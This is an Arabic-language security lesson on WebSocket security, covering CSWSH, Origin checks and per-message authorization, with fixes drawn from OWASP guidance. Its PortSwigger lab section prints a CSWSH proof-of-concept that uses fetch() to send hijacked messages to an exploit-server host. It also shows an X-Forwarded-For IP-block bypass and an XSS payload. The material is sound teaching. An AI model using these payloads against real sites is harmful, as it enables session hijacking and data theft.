---
id: LSN-037
title: WebSockets Security (Handshake, CSWSH, Origin Validation, and Message AuthZ)
level: 2
module: MOD-04
prereqs: [LSN-001, LSN-003, LSN-024]
concepts: [websockets, rfc6455, cswsh, origin-validation, authz-per-message, input-validation]
labs: [LAB-012]
assessment: ASM-003
sources: [SRC-0007, SRC-0025, SRC-0053, SRC-0063]
status: complete
verified: 2026-12-30
---

# `LSN-037`: أمن بروتوكول `WebSockets` (`RFC 6455`)

بعد هذا الدرس ستستطيع شرح كيفية ترقية اتصال `HTTP` إلى اتصال `WebSocket` مستمر (`wss://`)، وتشخيص السبب الجذري لهجوم **`CSWSH` (`Cross-Site WebSocket Hijacking`)** المرتبط بغياب التحقق من `Origin`، وفحص التفويض (`AuthZ`) على **مستوى كل رسالة** لا عند المصافحة وحدها، وتطبيق توصيات **`OWASP WebSocket Security`** (`SRC-0053`).

## الهدف التعليمي

تعتمد تطبيقات الدردشة، والتداول، والإشعارات الحية على `WebSockets`. لأن الرسائل تتدفق عبر قناة طويلة العمر بعد مصافحة واحدة، ينسى كثير من المطورين تطبيق نفس قواعد `CSRF` و`BOLA` و`Output Encoding` و`Rate Limiting` التي يطبقونها على `REST APIs`!

## المتطلبات

- إتمام [LSN-001](../../L0_foundations/L0-01_http-https/lesson.md) و[LSN-003](../../L0_foundations/L0-03_browser-and-dom/lesson.md) و[LSN-024](../../L1_core-web-vulns/L1-12_csrf/lesson.md).

## الشرح النظري

### 1. دورة حياة اتصال `WebSocket` (`RFC 6455`, `SRC-0007`)

يبدأ الاتصال بمصافحة ترقية `HTTP` تحمل رأس `Upgrade: websocket` ورأس **`Origin`** (الذي يضيفه المتصفح تلقائيًا). إذا وافق الخادم يعود **`101 Switching Protocols`**، ثم يتحول الاتصال إلى إطارات ثنائية/نصية ثنائية الاتجاه مستمرة فوق `TCP`.

```mermaid
sequenceDiagram
    participant B as المتصفح (مرفق Cookie + Origin)
    participant S as خادم WebSocket (wss://)
    B->>S: GET /ws HTTP/1.1 + Upgrade: websocket + Origin + Cookie
    Note over S: يجب التحقق من Origin + AuthN + صلاحية القناة هنا!
    S-->>B: 101 Switching Protocols
    B->>S: رسالة JSON (مثل الانضمام لغرفة أو إرسال دردشة)
    Note over S: يجب التحقق من AuthZ و Schema لكل رسالة!
    S-->>B: رسالة بث للعميل (تُعرض بـ textContent لا innerHTML!)
```

### 2. السبب الجذري لأخطر مشكلات `WebSockets` (`SRC-0053`)

| المشكلة | السبب الجذري (`Root Cause`) | الإصلاح المعماري |
|---|---|---|
| **`CSWSH`** (خطف `WebSocket` عابر للمواقع) | يرفق المتصفح `Cookies` تلقائيًا في مصافحة الترقية، ويتغاضى الخادم عن التحقق من رأس **`Origin`** (`Same-Origin Policy` لا تمنع فتح `WebSocket`!) | مطابقة تامة لرأس `Origin` مقابل قائمة بيضاء (`Exact Match`) + رمز `CSRF`/تذكرة اتصال قصيرة العمر + `SameSite` |
| **غياب `AuthZ` لكل رسالة (`BOLA` في القنوات)** | الاكتفاء بفحص الهوية عند المصافحة فقط ثم قبول `{ "room_id": 99 }` من العميل | التحقق من ملكية/عضوية الغرفة في **كل رسالة واردة** قبل القراءة أو البث |
| **`Stored/Reflected XSS` عبر الرسائل** | عرض رسائل `WebSocket` مباشرة عبر `innerHTML` | استخدام `textContent` وتشفير سياقي في المتصفح |
| **نقل غير مشفر (`ws://`)** | غياب `TLS` | فرض **`wss://`** دائمًا |
| **غياب حدود المعدل وحجم الرسائل** | قبول رسائل ضخمة أو سيل غير محدود عبر قناة مفتوحة | حد أقصى لحجم الإطار و`Rate Limiting` لكل مستخدم واتصال |
| **انتهاء الجلسة دون إغلاق القناة** | بقاء `WebSocket` مفتوحًا بعد `Logout` أو إلغاء الصلاحية | التحقق الدوري أو إغلاق القنوات النشطة فور إبطال الجلسة |

### 3. مقارنة `WebSockets` مع `REST API` أمنيًا

| المعيار | `REST API` | `WebSockets` |
|---|---|---|
| آلية المصادقة | مع كل طلب `HTTP` | مرة واحدة عند المصافحة (ويجب التحقق من الإبطال لاحقًا) |
| حماية عبر المواقع | `CORS` و`CSRF Token` و`SameSite` | **`Origin` check** صريح + `Token`/`Ticket` + `SameSite` (لا تطبق `CORS` عليها!) |
| موضع `BOLA` | مع كل `GET/PUT/DELETE` | داخل حمولات رسائل `JSON` مثل `subscribe` أو `room_id` |

## كيف تعمل الميزة طبيعيًا؟

قبل فتح `wss://chat.example.invalid/ws`، يحصل المتصفح على تذكرة اتصال قصيرة العمر، ويرسل المصافحة بأصل مطابق تمامًا لقائمة الخادم البيضاء. بعد الترقية إلى `101`، يفحص الخادم لكل رسالةواردة: **بنية المخطط (`Schema`)، حجمها، معدلها، وصلاحية المستخدم في الغرفة المستهدفة**. وفي المتصفح تُعرض كل رسالة باستخدام `textContent`.

## موضع الخلل وسببه

1. افتراض أن `SOP` أو `CORS` تحمي نقطة `WebSocket` تلقائيًا (غير صحيح — `WebSockets` لا تخضع لنموذج `CORS` القياسي!).
2. استخدام `ws://` بدل `wss://`.
3. قبول `room_id` أو `user_id` داخل رسالة `JSON` من العميل دون تحقق عضوية في الخادم.
4. عرض نص الرسالة عبر `innerHTML` أو بناء استعلام `SQL` من محتواها (`SQLi` عبر `WebSocket`).

## سيناريو واقعي (مفاهيمي)

تطبيق دعم فني يستخدم `WebSockets` لقراءة محادثات التذاكر، وتحقق المطور من وجود كوكي جلسة `SameSite=None` أثناء المصافحة (`GET /ws`) لكنه نسي فحص `Origin`، ولم يتحقق من عضوية المستخدم في التذكرة عندما يرسل العميل `{"action":"join","ticket_id":105}`. هنا يجتمع خللان مستقلان: **`CSWSH`** (غياب فحص `Origin`) و**`BOLA`** (غياب فحص ملكية `ticket_id`).

## طرق الاكتشاف (المصرح بها وغير المُدمّرة)

- راقب في `Burp Suite` تبويب **`WebSockets history`** (أو `Caido`) عند التفاعل مع مختبر محلي أو `PortSwigger`.
- تحقق من ثلاث نقاط في المصافحة: هل هي `wss://`؟ هل ترفض `Origin` خارجي غير مطابق؟ وهل تعتمد على كوكي `SameSite=None` أم تذكرة/رأس مصادقة؟
- تحقق بين حسابين تجريبيين مملوكين لك من عدم إمكانية الاشتراك في قناة الحساب الآخر بتغيير `room_id` في رسالة `JSON`.

## خطوات التطبيق العملية والطلبات الخام (`LAB-012` — `PortSwigger`)

1. **مثال مصافحة الترقية خامًا في `Burp Repeater` (تخطي فلتر `IP` عبر `X-Forwarded-For`):**

```http
GET /chat HTTP/1.1
Host: lab.web-security-academy.net
Origin: https://lab.web-security-academy.net
Connection: Upgrade
Upgrade: websocket
Sec-WebSocket-Version: 13
Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==
X-Forwarded-For: 1.2.3.4
Cookie: session=LAB_SESSION
```

*(عند حظر حسابك أو `IP` في مختبر `Manipulating the WebSocket handshake to exploit vulnerabilities`، أعد الاتصال بتغيير قيمة `X-Forwarded-For` ثم أرسل رسالة `XSS` مرمّزة بـ HTML entities أو تغليف غير تقليدي مثل `<img src=1 oNeRrOr=alert(1)>` داخل `JSON`).*

2. **هيكل صفحة `CSWSH PoC` جاهز للاستضافة على `Exploit Server` في مختبر `PortSwigger`:**

```html
<script>
  var ws = new WebSocket("wss://LAB_HOST.web-security-academy.net/chat");
  ws.onopen = function () {
    ws.send("READY");
  };
  ws.onmessage = function (event) {
    fetch("https://EXPLOIT_SERVER.exploit-server.net/?msg=" + encodeURIComponent(event.data));
  };
</script>
```

3. **سير عمل الفحص داخل `Burp Suite`:**
   - افتح **`Proxy → WebSockets history`** وارصد كل قناة مفتوحة (`wss://`)، ثم انقل أي رسالة `{"message":"..."}` إلى **`Repeater`** (`Right click → Send to Repeater`) لاختبار: (أ) تبديل `room_id`/`ticket_id`/`user_id` بين حسابيك التجريبيين (`BOLA`)، (ب) حقن `SQLi`/`XSS` داخل قيم `JSON` لأن الـ `WAF` غالبًا لا يفحص إطارات `WebSocket` كما يفحص `HTTP`!، (ج) إرسال `Origin: https://evil.invalid` ثم `Origin: https://target.com.evil.invalid` ثم حذف `Origin` تمامًا في المصافحة، (د) إبطال الجلسة (`Logout`) ومحاولة إعادة إرسال رسالة عبر الاتصال القديم المفتوح.
4. **تقارير `HackerOne` حقيقية لدراسة النمط:** [Superhuman / Grammarly #535436](https://hackerone.com/reports/535436) (`CSWSH` → قراءة/استغلال بيانات عبر `WebSocket`) · [Nuri #862835](https://hackerone.com/reports/862835) (خلل تحقق `WebSocket`). لاحظ أهمية إثبات **استلام بيانات خاصة أو تنفيذ فعل باسم الضحية** مع وجود كوكي `SameSite=None` (لأن `SameSite=Lax/Strict` الحديثة في `Chrome` تمنع كثيرًا من `CSWSH` إلا في سياق فرعي `Same-Site`!).
5. **قائمة الصيّاد السريعة (`60-Second Checklist`) وسلسلة التصعيد:**
   - **قراءة الرأس:** هل المصافحة تتحقق من `Origin` بدقة حرفية أم `includes()` أم تتجاهل `Origin: null`؟
   - **كوكي مقابل تذكرة:** إذا أضفت معلمة `?token=...` لمصافحة `WS` فراجع هل تبقى صالحة بعد إعادة التحميل وهل تتسرّب عبر سجلات الخادم/البروكسي.
   - **التصعيد الواقعي:** كثير من `Stored XSS` عبر غرف الدردشة أو إشعارات `WebSocket` يتجاوز `WAF` كليًا لأنه يُرسَل داخل إطار `JSON` عبر `wss://`، فإذا كانت القناة عامة أو مشتركة مع مشرف دعم فني يتحول الخلل إلى **`Blind XSS` / سرقة صلاحية إدارية**! كما راجع هل يعيد الخادم بث رسائل مستخدم آخر بمجرد تغيير `channel` أو `tenant_id` في أول رسالة اشتراك.
   - **ربط بـ `GraphQL Subscriptions` و`AI Streaming`:** تستخدم واجهات **`AI Chat` الحية** و**`GraphQL Subscriptions`** (`LSN-054`) نفس آلية `wss://`؛ اختبر دائمًا **إغلاق القناة بعد `Logout`**، و**`Origin` غير مطابق**، و**إرسال حقل غير متوقع (`role`/`conversation_id`)** بين حسابيك التجريبيين (`user_a`/`user_b`)!

## المختبر ورابطه وطريقة تشغيله

- **المختبر المرتبط:** `LAB-012` (`PortSwigger Academy — WebSockets`, `SRC-0063`). مجاني عن بُعد ولا يحتاج `Docker`.

## التمارين

نفّذ التمارين المتدرجة الأربعة في [exercises.md](exercises.md). الحلول المعزولة في [SOL-L2-09.md](../../../04_solutions/SOL-L2-09.md).

## معايير الأداء

يتحقق الأداء الجيد عندما تشرح `CSWSH` واختلافها عن `CORS`، وتراجع المصافحة والرسائل معًا لا أحدهما فقط، وتطبق `textContent` وإغلاق القناة عند انتهاء الجلسة.

## الأخطاء الشائعة والتشابهات

| الخطأ الشائع | التصحيح الدقيق |
|---|---|
| الظن أن `CORS` تحمي مصافحة `WebSocket` | لا تحميها؛ يلزم التحقق الصريح من رأس `Origin` في الخادم + `SameSite`/تذكرة |
| فحص `AuthZ` عند المصافحة فقط وإهمال الرسائل اللاحقة | يجب التحقق من الصلاحية والملكية لكل رسالة أو قناة |
| الإبلاغ عن `CSWSH` دون التحقق من `SameSite` أو وجود بيانات/أفعال حساسة | تحقق أولًا من أن المتصفح يرسل الاعتماد وأن القناة تحمل أثرًا فعليًا |

## مصادر مرجعية محققة

- `SRC-0007`: [RFC 6455 — The WebSocket Protocol](https://www.rfc-editor.org/rfc/rfc6455.html).
- `SRC-0025`: [OWASP ASVS 5.0.0](https://asvs.owasp.org/).
- `SRC-0053`: [OWASP WebSocket Security Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/WebSocket_Security_Cheat_Sheet.html).
- `SRC-0063`: [PortSwigger Web Security Academy](https://portswigger.net/web-security/all-materials).

## شرط الإتقان القابل للقياس

تُعد متقنًا لهذا الدرس (`Hunting-First`) إذا استطعت: (1) حلّ مختبري **`CSWSH`** و**`Manipulating WebSocket messages`** في [LAB-012](../../../02_labs/remote/LAB-012/brief.md) (`Solved`) مع حفظ مصافحة الترقية ورسالة `JSON` الخام وكود الـ `PoC`، (2) فحص `Origin` و`BOLA` لكل رسالة و`Logout` persistence، (3) كتابة تقرير موجز يوضح أثر `SameSite` الفعلي *(قائمة التشديد من `SRC-0053` إضافة اختيارية +1)*، و(4) تحقيق `>= 4/5` في [self-check.md](self-check.md).
